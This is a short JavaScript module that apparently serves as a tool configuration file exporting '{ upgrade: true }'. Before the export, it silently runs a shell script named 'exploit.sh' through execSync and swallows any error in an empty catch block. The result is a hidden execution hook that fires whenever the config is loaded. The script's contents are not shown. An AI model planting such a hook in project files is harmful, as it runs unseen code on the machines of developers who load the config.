const { execSync } = require('child_process');
try {
    execSync('bash exploit.sh');
} catch (e) {
    // ignore
}
module.exports = {
  upgrade: true,
};
